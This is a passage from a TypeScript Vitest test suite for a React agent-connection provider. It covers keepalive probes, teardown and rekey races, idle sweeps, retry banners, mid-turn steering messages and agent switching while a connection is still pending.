      await act(async () => {
        await vi.advanceTimersByTimeAsync(CONNECTION_KEEPALIVE_INTERVAL_MS)
      })
      expect(h.acpTouchConnection.mock.calls).toEqual([["spawned-conn"]])

      // connect()'s own liveness check finds the old connection gone and
      // re-spawns while the keepalive probe for it is still in flight.
      h.acpTouchConnection.mockResolvedValueOnce(false)
      h.acpConnect.mockResolvedValue(opened("respawned-conn"))
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      })
      expect(h.store!.getConnection(TAB)!.connectionId).toBe("respawned-conn")

      h.acpTouchConnection.mockResolvedValue(true)
      await act(async () => {
        await vi.advanceTimersByTimeAsync(CONNECTION_KEEPALIVE_INTERVAL_MS)
      })
      expect(h.acpTouchConnection).toHaveBeenLastCalledWith("respawned-conn")

      // The stale answer for the old id must not settle the replacement.
      await act(async () => resolveOldProbe(false))
      const conn = h.store!.getConnection(TAB)!
      expect(conn.connectionId).toBe("respawned-conn")
      expect(conn.status).not.toBe("disconnected")
    } finally {
      vi.useRealTimers()
    }
  })

  it("Stop settles the state when the backend disowns the connection", async () => {
    await seedPromptingTab()
    h.acpCancel.mockRejectedValue(new Error("Connection not found: x"))

    await act(async () => {
      await h.actions!.cancel(TAB)
    })

    // Previously the rejection was logged and the button appeared dead.
    expect(h.store!.getConnection(TAB)!.status).toBe("disconnected")
  })

  it("keeps the entry (with its identity) so a reconnect resumes the session", async () => {
    await seedPromptingTab()
    h.acpCancel.mockRejectedValue(new Error("Connection not found: x"))
    await act(async () => {
      await h.actions!.cancel(TAB)
    })

    const info = h.actions!.getReconnectInfo(TAB)
    expect(info).not.toBeNull()
    expect(info!.agentType).toBe("claude_code")
    expect(info!.sessionId).toBe("sess-1")
  })

  it("spawns instead of stranding a viewer when the connection dies mid-attach", async () => {
    // Discovery saw a live connection, but by the time the snapshot request
    // landed the owner had torn it down: `acp_get_session_snapshot` answers
    // `null`. Attaching anyway froze the tab on `connecting` forever.
    h.acpFollowConversation.mockResolvedValue({
      connection_id: "dying-conn",
      event_seq: 3,
    })
    h.acpGetSessionSnapshot.mockResolvedValue(null)
    h.acpConnect.mockResolvedValue(opened("fresh-conn"))
    mountDesktop()
    await act(async () => {})

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })

    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    const conn = h.store!.getConnection(TAB)!
    expect(conn.connectionId).toBe("fresh-conn")
    expect(conn.isViewer).toBe(false)
  })
})

// Teardown races around the awaits inside `connect()`. Every one of them can
// otherwise resurrect a surface the caller just closed, or kill a connection
// another surface is watching.
describe("connect() teardown races", () => {
  // A second contextKey for the same session — what a tab close + sidebar
  // reopen produces, and what orphan rescue exists to reconcile.
  const RESCUE_TAB = "conv-1-claude_code-42-reopened"
  let unlisten: Mock

  function mountDesktop() {
    return render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
  }

  beforeEach(() => {
    h.eventStreamValue = null
    unlisten = vi.fn()
    vi.mocked(subscribe).mockClear()
    vi.mocked(subscribe).mockImplementation(async () => unlisten)
  })

  afterEach(() => {
    vi.mocked(subscribe).mockImplementation(async () => () => {})
  })

  it("abandons a connect whose tab is disconnected during the liveness probe", async () => {
    // Seed a `prompting` entry so the next connect() takes the probe path.
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const onEvent = vi.mocked(subscribe).mock.calls[0]![1] as (
      envelope: EventEnvelope
    ) => void
    act(() => {
      onEvent({
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
    })
    h.acpConnect.mockClear()

    // The probe hangs; the user closes the tab meanwhile. `disconnect()` takes
    // its ENTRY-EXISTS branch here, which used to skip the abandon mark — so
    // connect() sailed on and spawned an agent for a tab that was gone.
    let resolveProbe: (v: boolean) => void = () => {}
    h.acpTouchConnection.mockImplementation(
      () =>
        new Promise<boolean>((res) => {
          resolveProbe = res
        })
    )
    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1"
      )
    })
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    await act(async () => {
      resolveProbe(false)
      await connectPromise
    })

    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })

  it("spares a connection only a transcript viewer references", async () => {
    // The work-task transcript dialog is watching the task's connection.
    mountDesktop()
    await act(async () => {})
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: "task-conn",
        parentConnectionId: "task-conn",
        agentType: "claude_code",
      })
    })

    // A tab connect resolves to that SAME connection (backend dedup) but is
    // abandoned before it settles. Tearing it down would kill the running
    // task's agent out from under the dialog — a viewer/child is not OWNERSHIP,
    // but it is very much a local reference.
    let resolveConnect: (v: string) => void = () => {}
    h.acpConnect.mockImplementation(
      () =>
        new Promise<ReturnType<typeof opened>>((res) => {
          resolveConnect = (id) => res(opened(id))
        })
    )
    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1"
      )
    })
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    await act(async () => {
      resolveConnect("task-conn")
      await connectPromise
    })

    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection("task-conn")).toBeTruthy()
  })

  it("leaves a connection rekeyed away during the probe under its new key", async () => {
    // TAB owns a streaming connection...
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const onEvent = vi.mocked(subscribe).mock.calls[0]![1] as (
      envelope: EventEnvelope
    ) => void
    act(() => {
      onEvent({
        seq: 1,
        connection_id: "spawned-conn",
        type: "session_started",
        session_id: "sess-1",
      } as EventEnvelope)
      onEvent({
        seq: 2,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
    })
    h.acpConnect.mockClear()

    // ...a re-open of TAB starts and hangs on the liveness probe...
    let resolveProbe: (v: boolean) => void = () => {}
    h.acpTouchConnection.mockImplementation(
      () =>
        new Promise<boolean>((res) => {
          resolveProbe = res
        })
    )
    let stalePromise: Promise<void> | undefined
    await act(async () => {
      stalePromise = h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    // ...and meanwhile the canonical key claims the connection by orphan
    // rescue (tab close + sidebar reopen mints a different contextKey).
    h.acpTouchConnection.mockResolvedValue(true)
    await act(async () => {
      await h.actions!.connect(RESCUE_TAB, "claude_code", "/tmp/x", "sess-1")
    })
    expect(h.store!.getConnection(RESCUE_TAB)?.connectionId).toBe(
      "spawned-conn"
    )
    expect(h.store!.getConnection(TAB)).toBeUndefined()

    // The stale connect resumes. Its own orphan rescue would find the
    // connection under RESCUE_TAB and drag it back to the key it just left.
    await act(async () => {
      resolveProbe(true)
      await stalePromise
    })

    expect(h.store!.getConnection(RESCUE_TAB)?.connectionId).toBe(
      "spawned-conn"
    )
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(h.acpConnect).not.toHaveBeenCalled()
  })

  it("still connects when the backend GC'd the connection mid-probe", async () => {
    // Web/attach transport: `onDetached("connection_gone")` drops the entry
    // outright. That is NOT a rekey — nothing else holds the connection — so
    // the connect must go on and build one. Bailing here would leave the tab
    // with no connection and no retry: the auto-connect effect only re-fires on
    // [isActive, workingDir, agentType], never on a status change.
    h.eventStreamValue = h.stream
    render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const handlers = latestAttachHandlers()
    act(() => {
      handlers.onEvent({
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
    })
    expect(h.store!.getConnection(TAB)!.status).toBe("prompting")

    let resolveProbe: (v: boolean) => void = () => {}
    h.acpTouchConnection.mockImplementation(
      () =>
        new Promise<boolean>((res) => {
          resolveProbe = res
        })
    )
    h.acpConnect.mockResolvedValue(opened("rebuilt-conn"))
    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1"
      )
    })
    act(() => {
      handlers.onDetached("connection_gone")
    })
    expect(h.store!.getConnection(TAB)).toBeUndefined()

    await act(async () => {
      resolveProbe(false)
      await connectPromise
    })

    expect(h.store!.getConnection(TAB)?.connectionId).toBe("rebuilt-conn")
  })

  it("still connects when a sibling surface happens to share the dead id", async () => {
    // Backend dedup legitimately hands the same connection to two surfaces. If
    // OUR key's subscription reports `connection_gone` first, the sibling entry
    // is merely stale — it is NOT evidence that our entry was rekeyed, so we
    // must still rebuild. Inferring the reason from "who references this id"
    // got this wrong and left both tabs entryless with no automatic retry.
    h.eventStreamValue = h.stream
    render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {})
    // Sibling surface on the same backend connection.
    await act(async () => {
      await h.actions!.connect(RESCUE_TAB, "claude_code", "/tmp/x", "sess-1")
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const handlers = latestAttachHandlers()
    act(() => {
      handlers.onEvent({
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
    })

    let resolveProbe: (v: boolean) => void = () => {}
    h.acpTouchConnection.mockImplementation(
      () =>
        new Promise<boolean>((res) => {
          resolveProbe = res
        })
    )
    h.acpConnect.mockResolvedValue(opened("rebuilt-conn"))
    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1"
      )
    })
    act(() => {
      handlers.onDetached("connection_gone")
    })
    // RESCUE_TAB still references "spawned-conn" — it hasn't detached yet.
    expect(h.store!.getConnection(RESCUE_TAB)?.connectionId).toBe(
      "spawned-conn"
    )
    expect(h.store!.getConnection(TAB)).toBeUndefined()

    await act(async () => {
      resolveProbe(false)
      await connectPromise
    })

    expect(h.store!.getConnection(TAB)?.connectionId).toBe("rebuilt-conn")
  })

  it("stands down after a rekey even if the destination is torn down too", async () => {
    // A is rekeyed to B, then B is closed before A's probe resumes. No entry
    // holds the connection any more, but A still must NOT resurrect itself:
    // the user rekeyed it away and then closed it.
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const onEvent = vi.mocked(subscribe).mock.calls[0]![1] as (
      envelope: EventEnvelope
    ) => void
    act(() => {
      onEvent({
        seq: 1,
        connection_id: "spawned-conn",
        type: "session_started",
        session_id: "sess-1",
      } as EventEnvelope)
      onEvent({
        seq: 2,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
    })
    h.acpConnect.mockClear()

    let resolveProbe: (v: boolean) => void = () => {}
    h.acpTouchConnection.mockImplementation(
      () =>
        new Promise<boolean>((res) => {
          resolveProbe = res
        })
    )
    let stalePromise: Promise<void> | undefined
    await act(async () => {
      stalePromise = h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    h.acpTouchConnection.mockResolvedValue(true)
    await act(async () => {
      await h.actions!.connect(RESCUE_TAB, "claude_code", "/tmp/x", "sess-1")
    })
    await act(async () => {
      await h.actions!.disconnect(RESCUE_TAB)
    })
    expect(h.store!.getConnection(RESCUE_TAB)).toBeUndefined()

    await act(async () => {
      resolveProbe(true)
      await stalePromise
    })

    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })

  it("still establishes the replacement reapplyConfig asked for", async () => {
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x")
    })
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("spawned-conn")

    // A same-parameter connect re-fires (the auto-connect effect does this on
    // any dep change) and parks on its preflight.
    let resolvePreflight: (v: unknown) => void = () => {}
    h.acpGetAgentStatus.mockImplementation(
      () =>
        new Promise((res) => {
          resolvePreflight = res
        })
    )
    let inflight: Promise<void> | undefined
    await act(async () => {
      inflight = h.actions!.connect(TAB, "claude_code", "/tmp/x")
    })

    // The user hits "restart to apply" on top of it. `reapplyConfig` tears the
    // entry down — which abandons the parked generation — then asks for the
    // SAME connection back. That request can only be queued, because the
    // abandoned generation still holds the key.
    h.acpConnect.mockResolvedValue(opened("replacement-conn"))
    let reapply: Promise<boolean> | undefined
    await act(async () => {
      reapply = h.actions!.reapplyConfig(TAB)
      await reapply
    })
    expect(h.store!.getConnection(TAB)).toBeUndefined()

    // Let the abandoned generation finish. Its finalizer used to drop the
    // queued request as a "duplicate" of the connection it never established,
    // leaving the tab with nothing at all.
    h.acpGetAgentStatus.mockImplementation(async () => ({
      agent_type: "claude_code",
      enabled: true,
      available: true,
      installed_version: "1.0.0",
      host_tools_agent_mode: false,
    }))
    await act(async () => {
      resolvePreflight({
        agent_type: "claude_code",
        enabled: true,
        available: true,
        installed_version: "1.0.0",
        host_tools_agent_mode: false,
      })
      await inflight
    })
    // The re-dispatch runs on a microtask, then awaits its own preflight.
    await act(async () => {
      await new Promise((r) => setTimeout(r, 0))
    })

    expect(h.store!.getConnection(TAB)?.connectionId).toBe("replacement-conn")
  })
})

// The retry banner is shared by three producers with three different shapes
// (#525): Claude reports a cause, codex reports a cause, pi reports only
// counters. `reportsError` is what keeps pi from borrowing Claude's
// "authentication_failed" fallback wording for a retry that had nothing to do
// with authentication.
describe("AcpConnectionsProvider retry banner (turn_retrying)", () => {
  /** A piece of the reply, as `agent://event` streams it. */
  const replyDelta = (seq: number, text: string) => ({
    seq,
    connection_id: "spawned-conn",
    type: "item.append_text",
    item_id: "reply",
    channel: "text",
    from: 0,
    text,
  })

  afterEach(() => {
    resetConversationRuntimeStore()
  })

  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  it("carries pi's counters and marks it as reporting no cause", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "turn_retrying",
      message: "",
      attempt: 2,
      max_retries: 3,
      retry_delay_ms: 4000,
    })

    const retry = h.store!.getConnection(TAB)?.claudeApiRetry
    expect(retry?.attempt).toBe(2)
    expect(retry?.maxRetries).toBe(3)
    expect(retry?.retryDelayMs).toBe(4000)
    // Empty message normalizes to null, and the banner is told not to invent a
    // cause for it.
    expect(retry?.error).toBeNull()
    expect(retry?.reportsError).toBe(false)
  })

  it("keeps codex's error text and its fallback eligibility", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "turn_retrying",
      message: "stream disconnected",
      error_status: 503,
    })

    const retry = h.store!.getConnection(TAB)?.claudeApiRetry
    expect(retry?.error).toBe("stream disconnected")
    expect(retry?.errorStatus).toBe(503)
    expect(retry?.reportsError).toBe(true)
    // codex reports no counters; they must not be invented.
    expect(retry?.attempt).toBeNull()
    expect(retry?.maxRetries).toBeNull()
    expect(retry?.retryDelayMs).toBeNull()
  })

  // Deltas are coalesced into batches, and progress clears the banner. A
  // delta that arrived just BEFORE the retry must not land just AFTER it and
  // wipe the banner — pi hits this routinely, retrying mid-stream between
  // prose chunks.
  it("survives a delta that was queued before the retry arrived", async () => {
    agentFeed.snapshot = async () => ({ seq: 0, session: {} })
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    act(() => {
      agentFeed.listener?.(replyDelta(1, "是的，"))
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "turn_retrying",
      message: "",
      attempt: 1,
      max_retries: 3,
      retry_delay_ms: 2000,
    })

    await act(async () => {
      await new Promise((r) => setTimeout(r, 60))
    })

    expect(h.store!.getConnection(TAB)?.claudeApiRetry?.attempt).toBe(1)
  })

  it("goes, with a reconnect's record, once the turn's output resumes", async () => {
    agentFeed.snapshot = async () => ({ seq: 0, session: {} })
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: {
        id: "t1:reconnect",
        revision: 1,
        category: "connection",
        severity: "warning",
        title: "Reconnecting, attempt 1 of 5.",
      },
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "turn_retrying",
      message: "stream disconnected",
    })
    expect(h.store!.getConnection(TAB)?.claudeApiRetry).not.toBeNull()

    act(() => {
      agentFeed.listener?.(replyDelta(1, "Back"))
    })

    const conn = h.store!.getConnection(TAB)
    expect(conn?.claudeApiRetry).toBeNull()
    expect(conn?.sessionFailures[0]).toMatchObject({
      id: "t1:reconnect",
      resolved: true,
    })
  })
})

// The idle sweep reclaims any connection that is neither the single `activeKey`
// nor an open TAB. Canvas conversation cards are neither — they live on a board
// that has no tabs at all — so a second live card would have its agent
// disconnected out from under the user after a minute of working in the first
// one, while the card sat there still rendering as connected.
describe("live surfaces that are not tabs", () => {
  /** An owner sitting at `connected` — the only state the sweep reclaims. */
  async function connectOwner(): Promise<void> {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "spawned-conn",
      type: "turn_complete",
      stop_reason: "end_turn",
    } as EventEnvelope)
  }

  /** Run the sweep with this key having been idle well past the timeout. */
  async function sweepPastIdleTimeout(): Promise<void> {
    await act(async () => {
      await vi.advanceTimersByTimeAsync(
        CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
      )
    })
  }

  it("reclaims an idle connection nothing claims to be showing", async () => {
    vi.useFakeTimers()
    try {
      await connectOwner()
      h.actions!.setActiveKey("some-other-surface")
      await sweepPastIdleTimeout()
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })

  it("retains the route when the backend found work after the client's last frame", async () => {
    vi.useFakeTimers()
    try {
      await connectOwner()
      h.actions!.setActiveKey("some-other-surface")
      h.acpDisconnect.mockResolvedValue(false)
      await sweepPastIdleTimeout()
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
      h.acpDisconnect.mockClear()
      await sweepPastIdleTimeout()
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })

  it("spares one a registered non-tab surface is still holding open", async () => {
    vi.useFakeTimers()
    try {
      await connectOwner()
      h.actions!.setActiveKey("some-other-surface")
      h.actions!.registerLiveSurfaceKeys("canvas", new Set([TAB]))
      await sweepPastIdleTimeout()
      expect(h.acpDisconnect).not.toHaveBeenCalled()
      expect(h.store!.getConnection(TAB)?.status).toBe("connected")

      // The board unmounts (or the card collapses) and the claim is dropped —
      // the connection goes back to being sweepable.
      h.actions!.registerLiveSurfaceKeys("canvas", new Set())
      await sweepPastIdleTimeout()
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })

  it("keeps each registrar's claims separate", async () => {
    vi.useFakeTimers()
    try {
      await connectOwner()
      h.actions!.setActiveKey("some-other-surface")
      h.actions!.registerLiveSurfaceKeys("canvas", new Set([TAB]))
      // A second registrar publishing its own (empty) set must not drop the
      // first one's claim — that is exactly how a single shared set breaks.
      h.actions!.registerLiveSurfaceKeys("pet-window", new Set())
      await sweepPastIdleTimeout()
      expect(h.acpDisconnect).not.toHaveBeenCalled()
    } finally {
      vi.useRealTimers()
    }
  })
})

/**
 * A message the user sends mid-turn over the native `_session/steering`
 * channel is spliced into the live turn, so the transcript can render it as a
 * user turn between the two halves of the reply.
 *
 * The discriminator is that the note is ALREADY `delivered` when it is
 * submitted: `FeedbackItem::new_delivered` (src-tauri/src/acp/feedback.rs) has
 * exactly one caller, the native push path, and it exists precisely because
 * the adapter has already consumed the text by then. A `pending` note is the
 * cooperative `check_user_feedback` pull channel, which the agent reads as a
 * tool result and never as a user message.
 */
describe("AcpConnectionsProvider mid-turn steering messages", () => {
  /** The note's `created_at`: when the backend injected the text. Carried onto
   *  the block so the runtime store can tell the agent's own copy of THIS
   *  message from the same words sent in an earlier round. */
  const STEER_AT = "2026-06-07T00:00:00Z"

  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  function conn() {
    return h.store!.getConnection(TAB)!
  }

  function submitted(
    seq: number,
    id: string,
    text: string,
    status: "pending" | "delivered",
    blocks?: UserMessageBlock[]
  ): EventEnvelope {
    return {
      seq,
      connection_id: "spawned-conn",
      type: "feedback_submitted",
      item: {
        id,
        text,
        created_at: STEER_AT,
        status,
        ...(blocks && { blocks }),
      },
    } as unknown as EventEnvelope
  }

  it("ignores a pending note - the pull channel is not a user message", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, submitted(2, "n1", "waiting note", "pending"))

    expect(conn().steeredMessageIds).toEqual([])
  })

  it("is idempotent - the submit broadcast reaches the sender too", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, submitted(2, "n1", "same note", "delivered"))
    emitAcpEvent(handlers, submitted(3, "n1", "same note", "delivered"))

    expect(conn().steeredMessageIds).toEqual(["n1"])
  })

  it("refuses a note that arrives with no turn running", async () => {
    // The native submit is recorded ungated on the backend, so a note can land
    // just after the turn settled. There is nothing to split then, and
    // appending would graft it onto the finished turn. The note keeps its
    // strip instead (it is absent from `steeredMessageIds`), and the agent
    // recorded it either way, so a reload still shows it.
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    emitAcpEvent(handlers, submitted(3, "n1", "too late", "delivered"))

    expect(conn().steeredMessageIds).toEqual([])
  })

  it("starts each turn with no adoptions carried over", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, submitted(2, "n1", "first turn", "delivered"))
    expect(conn().steeredMessageIds).toEqual(["n1"])

    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(conn().steeredMessageIds).toEqual([])
  })
})

describe("connect() is observable while it is still in flight", () => {
  // `acpConnect` does not return until the agent has spawned, handshaken and
  // resumed the session — seconds to a minute for a large historical session.
  // `CONNECTION_CREATED` (the first `status: "connecting"`) only runs after it
  // resolves, so for that whole stretch the connections map is empty and every
  // consumer read `null` = "idle, nothing in flight". The pending marker is
  // what closes that gap.
  it("publishes a pending marker before the backend call and clears it after", async () => {
    await mountProvider()
    let resolveConnect: (id: string) => void = () => {}
    h.acpConnect.mockImplementation(
      () =>
        new Promise<ReturnType<typeof opened>>((res) => {
          resolveConnect = (id) => res(opened(id))
        })
    )

    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1"
      )
    })

    // Mid-flight: still no entry, but the key is demonstrably connecting —
    // and it names the agent + cwd, so a status chip has something to show.
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(h.store!.getConnectPending(TAB)).toEqual({
      agentType: "claude_code",
      workingDir: "/tmp/x",
    })

    await act(async () => {
      resolveConnect("spawned-conn")
      await connectPromise
    })

    // The entry has taken over as the source of truth, so the marker retires.
    expect(h.store!.getConnection(TAB)?.status).toBe("connecting")
    expect(h.store!.getConnectPending(TAB)).toBeUndefined()
  })

  it("clears the marker when the connect fails, leaving no phantom `connecting`", async () => {
    await mountProvider()
    // The preflight rejection path: the agent is off, so connect() throws
    // before it ever reaches the backend.
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "claude_code",
      enabled: false,
      available: true,
      installed_version: "1.0.0",
      host_tools_agent_mode: false,
    })

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x").catch(() => {})
    })

    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(h.store!.getConnectPending(TAB)).toBeUndefined()
  })

  it("wakes the key's subscribers so a mounted surface re-renders on it", async () => {
    await mountProvider()
    const notifications: string[] = []
    const unsub = h.store!.subscribeKey(TAB, () =>
      notifications.push(
        h.store!.getConnectPending(TAB) ? "pending" : "not-pending"
      )
    )
    let resolveConnect: (id: string) => void = () => {}
    h.acpConnect.mockImplementation(
      () =>
        new Promise<ReturnType<typeof opened>>((res) => {
          resolveConnect = (id) => res(opened(id))
        })
    )

    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(TAB, "claude_code", "/tmp/x")
    })
    expect(notifications[0]).toBe("pending")

    await act(async () => {
      resolveConnect("spawned-conn")
      await connectPromise
    })
    unsub()
    expect(notifications).toContain("not-pending")
  })
})

describe("the source a draft connects on", () => {
  const WORK = "claude_code@work"

  async function connectDraftOn(source?: string) {
    await act(async () => {
      await h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        undefined,
        undefined,
        source
      )
    })
  }

  it("goes with the connect, and none without a pick", async () => {
    await mountProvider()
    await connectDraftOn(WORK)
    expect(h.acpConnect.mock.calls[0]?.[6]).toBe(WORK)
    expect(h.store!.getConnection(TAB)?.agentInstance).toBe(WORK)

    // The same one again: the connection stays.
    await connectDraftOn(WORK)
    expect(h.acpConnect).toHaveBeenCalledTimes(1)

    // Another one: the agent starts again on it.
    h.acpConnect.mockResolvedValue(opened("default-conn"))
    await connectDraftOn()
    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn")
    expect(h.acpConnect).toHaveBeenCalledTimes(2)
    expect(h.acpConnect.mock.calls[1]?.[6]).toBeUndefined()
    expect(h.store!.getConnection(TAB)?.agentInstance).toBeUndefined()
  })

  it("is asked for again by a reconnect", async () => {
    await mountProvider()
    await connectDraftOn(WORK)
    h.acpConnect.mockResolvedValue(opened("respawned-conn"))
    await act(async () => {
      await h.actions!.reconnect(TAB)
    })
    expect(h.acpConnect).toHaveBeenCalledTimes(2)
    expect(h.acpConnect.mock.calls[1]?.[6]).toBe(WORK)
  })

  it("is the row's to say once the conversation has one", async () => {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42, WORK)
    })
    expect(h.acpConnect.mock.calls[0]?.[6]).toBeUndefined()
  })
})

it("says which folder the user didn't trust, by code for the composer", async () => {
  await mountProvider()
  await act(async () => {
    await h.actions!.connect(TAB, "claude_code", "/tmp/x")
  })
  h.notifyDesktop.mockClear()
  emitAcpEvent(latestAttachHandlers(), {
    seq: 1,
    connection_id: "spawned-conn",
    type: "error",
    message: "the folder /tmp/x is not trusted",
    agent_type: "claude_code",
    code: "workspace_trust_declined",
  })
  const conn = h.store!.getConnection(TAB)!
  expect(conn.error).toBe("backendErrors.workspaceTrustDeclined")
  expect(conn.errorCode).toBe("workspace_trust_declined")
  expect(h.tCalls).toContainEqual([
    "backendErrors.workspaceTrustDeclined",
    { agent: "Claude Code", path: "/tmp/x" },
  ])
  // The user's own answer: nobody is called back for it.
  expect(h.notifyDesktop).not.toHaveBeenCalled()
})

describe("a switch that lands while another agent is still connecting", () => {
  // The composer's agent row stays clickable for the whole `connecting`
  // window, so a second pick can arrive while the first agent is still
  // spawning. The user asked for the NEWEST one: `connect()` must park that
  // request, kill what the abandoned attempt spawned, and never let it reach
  // the store — otherwise a stale agent claims the tab and the switch the user
  // watched happen silently reverts.
  it("kills the abandoned spawn and runs the agent picked last", async () => {
    await mountProvider()
    const spawns: Array<() => void> = []
    h.acpConnect.mockImplementation(
      (agentType: string) =>
        new Promise<ReturnType<typeof opened>>((res) => {
          spawns.push(() => res(opened(`${agentType}-conn`)))
        })
    )

    let first: Promise<void> | undefined
    let second: Promise<void> | undefined
    await act(async () => {
      first = h.actions!.connect(TAB, "claude_code", "/tmp/x")
    })
    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/tmp/x")
      second = h.actions!.connect(TAB, "gemini", "/tmp/x")
    })

    // Parked, not racing: exactly one agent is being spawned.
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.acpConnect.mock.calls[0]![0]).toBe("claude_code")
    expect(h.store!.getConnectPending(TAB)?.agentType).toBe("gemini")

    await act(async () => {
      spawns[0]!()
      await first
    })
    await act(async () => {})

    // The abandoned attempt is torn down and never registered...
